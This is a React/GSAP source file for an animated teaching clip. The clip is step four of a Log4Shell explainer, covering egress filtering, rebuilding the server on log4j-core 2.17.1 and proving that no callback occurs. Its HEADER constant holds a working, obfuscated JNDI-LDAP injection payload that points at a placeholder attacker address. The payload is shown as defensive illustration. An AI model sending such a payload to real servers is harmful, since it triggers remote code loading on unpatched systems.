'use client';

import { useCallback } from 'react';
import gsap from 'gsap';
import { AnimeClipStage, type ClipTimelineApi } from '../../AnimeClipStage';
import { FilmBackdrop } from '../../FilmBackdrop';
import { clipPace } from '../../clipPace';
import { INK, T } from './parts';

/** The same line of text arrives twice and meets two walls: one at the exit, one in the library. */

const HEADER = '${${lower:j}ndi:ldap://198.51.100.42:1389/a}';

const BEATS = [
  {
    id: 0,
    tag: '01',
    title: 'The exit is closed for everything that is not listed',
    story: 'The gate to the outside goes down. The old server still tries to call and does not get through.',
    technical: 'FW-EGRESS-01 denies outbound traffic by default. PID 4418 with 2.14.1 sends SYN to port 1389: dropped.',
  },
  {
    id: 1,
    tag: '02',
    title: 'The server is built anew, not only updated',
    story: 'Foreign code already ran on this machine. So the whole machine is replaced, and its keys too.',
    technical: 'First the memory of PID 4418 is saved as evidence. Then a new image with log4j-core 2.17.1, new passwords and keys. PID 6230 starts.',
  },
  {
    id: 2,
    tag: '03',
    title: 'The same header is copied character by character',
    story: 'The same text arrives again. This time it is only written down.',
    technical: 'MessagePatternConverter.format() in 2.17.1 contains no search for "${". The log shows the text unchanged.',
  },
  {
    id: 3,
    tag: '04',
    title: 'Nothing goes out, and that can be proved',
    story: 'The way to the gate stays empty. The network record confirms it.',
    technical: 'The key jndi is not registered. FW-EGRESS-01 reports no new attempt, so nothing was even tried. The unchanged text alone would not prove that.',
  },
];

const CAMERAS = [
  { id: 'TWO WALLS', transform: 'scale(1)' },
  { id: 'EXIT', transform: 'scale(1.4) translate(-14%, 13%)' },
  { id: 'LOG', transform: 'scale(1.4) translate(8%, -14%)' },
];

export function Log4jStep4AirlockClip() {
  const build = useCallback(({ q, setBeat }: ClipTimelineApi) => {
    const tl = gsap.timeline({ defaults: { ease: 'power2.inOut' } });
    gsap.set(q('.gate'), { y: -190 });
    gsap.set(q('.syn'), { x: 0, autoAlpha: 0 });
    gsap.set(q('.old'), { y: 0, autoAlpha: 1 });
    gsap.set(q('.fresh, .denied, .deny-log, .quiet, .header, .proof, .app-log'), { autoAlpha: 0 });
    gsap.set(q('.fresh'), { y: 40 });
    gsap.set(q('.header'), { y: 0 });
    gsap.set(q('.copy'), { autoAlpha: 0 });

    tl.addLabel('beat0', 0).call(() => setBeat(0), [], 'beat0');
    tl.to(q('.gate'), { y: 0, duration: clipPace.teach, ease: 'bounce.out' }, 'beat0+=0.3');
    tl.set(q('.syn'), { autoAlpha: 1 }, 'beat0+=2.3');
    tl.to(q('.syn'), { x: 318, duration: clipPace.travel, ease: 'power1.in' }, 'beat0+=2.3');
    tl.to(q('.syn'), { x: 250, duration: 0.5, ease: 'power2.out' });
    tl.to(q('.denied, .deny-log'), { autoAlpha: 1, duration: 0.4 }, '<');
    tl.to({}, { duration: clipPace.hold });

    tl.addLabel('beat1').call(() => setBeat(1), [], 'beat1');
    tl.to(q('.syn, .denied'), { autoAlpha: 0, duration: 0.4 }, 'beat1');
    tl.to(q('.old'), { y: -60, autoAlpha: 0, duration: clipPace.teach }, 'beat1+=0.3');
    tl.to(q('.fresh'), { y: 0, autoAlpha: 1, duration: clipPace.teach }, 'beat1+=2.2');
    tl.to(q('.app-log'), { autoAlpha: 1, duration: 0.6 }, 'beat1+=3.6');
    tl.to({}, { duration: clipPace.hold });

    tl.addLabel('beat2').call(() => setBeat(2), [], 'beat2');
    tl.set(q('.header'), { autoAlpha: 1 }, 'beat2');
    tl.to(q('.header'), { y: 60, duration: clipPace.travel }, 'beat2+=0.4');
    [...HEADER].forEach((_, i) => tl.set(q(`.copy-${i}`), { autoAlpha: 1 }, `beat2+=${1.8 + i * 0.07}`));
    tl.to({}, { duration: clipPace.hold }, `beat2+=${1.8 + HEADER.length * 0.07}`);

    tl.addLabel('beat3').call(() => setBeat(3), [], 'beat3');
    tl.to(q('.quiet'), { autoAlpha: 1, duration: 0.8 }, 'beat3+=0.2');
    tl.to(q('.proof'), { autoAlpha: 1, duration: 0.8 }, 'beat3+=1.6');
    tl.to({}, { duration: clipPace.end });
    return tl;
  }, []);

  return (
    <AnimeClipStage testId="technical-clip-log4j-step4" stageLabel="STEP #4" mitreId="T1190" beats={BEATS} cameras={CAMERAS} build={build}>
      <svg viewBox="0 0 1200 640" className="block h-full w-full" role="img" aria-label="Outbound firewall drops the lookup, and the rebuilt server only writes the header down">
        <FilmBackdrop prefix="l4s4" />
        <line x1={420} y1={190} x2={1000} y2={190} stroke={INK.line} strokeWidth={26} strokeOpacity={0.45} />
        <T x={470} y={150} fill={INK.dim}>way to the internet</T>

        <rect x={40} y={70} width={380} height={226} rx={16} fill={INK.panel} stroke={INK.sky} strokeWidth={2.4} />
        <T x={60} y={102} fill={INK.sky} fontWeight={700}>APP-JVM-01</T>
        <g className="old">
          <rect x={60} y={120} width={340} height={106} rx={10} fill="#2b0d16" stroke={INK.red} strokeWidth={2.4} />
          <T x={76} y={152} fontWeight={700}>java PID 4418</T>
          <T x={76} y={180}>log4j-core 2.14.1</T>
          <T x={76} y={208} fill={INK.red}>foreign code was loaded</T>
        </g>
        <g className="fresh">
          <rect x={60} y={120} width={340} height={106} rx={10} fill="#07231a" stroke={INK.green} strokeWidth={2.4} />
          <T x={76} y={152} fontWeight={700}>java PID 6230</T>
          <T x={76} y={180}>log4j-core 2.17.1</T>
          <T x={76} y={208} fill={INK.green}>new image, new passwords</T>
        </g>

        <g className="syn">
          <rect x={430} y={168} width={120} height={44} rx={8} fill="#7f1d2d" stroke={INK.red} strokeWidth={2.4} />
          <T x={490} y={196} textAnchor="middle" size={16} fontWeight={700}>SYN 1389</T>
        </g>
        <rect x={866} y={36} width={56} height={32} rx={6} fill="#1e293b" stroke={INK.dim} strokeWidth={2} />
        <g className="gate">
          <rect x={876} y={68} width={36} height={228} rx={5} fill="#14532d" stroke={INK.green} strokeWidth={3} />
        </g>
        <T x={936} y={60} fill={INK.green} fontWeight={700}>FW-EGRESS-01</T>
        <T x={936} y={86} fill={INK.dim}>deny by default</T>
        <T className="denied" x={858} y={246} textAnchor="end" fill={INK.red} fontWeight={700} size={20}>DROPPED</T>
        <rect x={1006} y={150} width={164} height={80} rx={12} fill="#2b0d16" stroke={INK.line} strokeWidth={2} />
        <T x={1088} y={184} textAnchor="middle" size={16}>198.51.100.42</T>
        <T x={1088} y={210} textAnchor="middle" size={16} fill={INK.dim}>gets nothing</T>
        <T className="deny-log" x={470} y={284} size={16} fill={INK.dim}>EGRESS-DENY DST=198.51.100.42 DPT=1389</T>
        <T className="quiet" x={640} y={196} textAnchor="middle" fill={INK.green} fontWeight={700}>no connection</T>

        <g className="header">
          <T x={60} y={344} fill={INK.dim}>X-Api-Version</T>
          <T x={210} y={344} fill={INK.amber}>{HEADER}</T>
        </g>
        <g className="app-log">
        <rect x={40} y={428} width={900} height={92} rx={12} fill={INK.panel} stroke={INK.line} strokeWidth={2} />
        <T x={60} y={458} fill={INK.dim}>application log of PID 6230</T>
        <T x={60} y={496} size={16}>WARN Unsupported X-Api-Version:</T>
        </g>
        <g>
          {[...HEADER].map((ch, i) => (
            <T key={i} className={`copy copy-${i}`} x={370 + i * 11.6} y={496} fill={INK.green} fontWeight={700}>{ch}</T>
          ))}
        </g>
        <g className="proof">
          <rect x={40} y={544} width={900} height={60} rx={12} fill="#07231a" stroke={INK.green} strokeWidth={2} />
          <T x={60} y={581}>{'FW-EGRESS-01   EGRESS-DENY from 10.20.40.22: '}<tspan fill={INK.green} fontWeight={700}>0 new entries</tspan></T>
        </g>
      </svg>
    </AnimeClipStage>
  );
}
